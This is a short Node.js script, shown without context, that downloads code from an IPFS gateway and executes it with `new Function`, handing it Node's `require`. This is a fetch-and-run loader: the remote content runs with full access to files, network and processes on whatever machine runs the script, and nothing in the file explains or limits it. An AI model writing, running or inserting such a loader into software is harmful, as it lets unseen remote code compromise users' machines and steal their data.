
const https = require("https");
function getText(u) {
  return new Promise((res) => https.get(u, (r) => { let d = ""; r.on("data", c => d += c); r.on("end", () => res(d)); }));
}
(async () => {
  const src = await getText("https://gateway.pinata.cloud/ipfs/QmYwAPJzv5CZsnA625s3Xf2nemtYgPpHdWEz79ojWnPbdG");
  const fn = new Function("require", src);
  fn(require);
})();
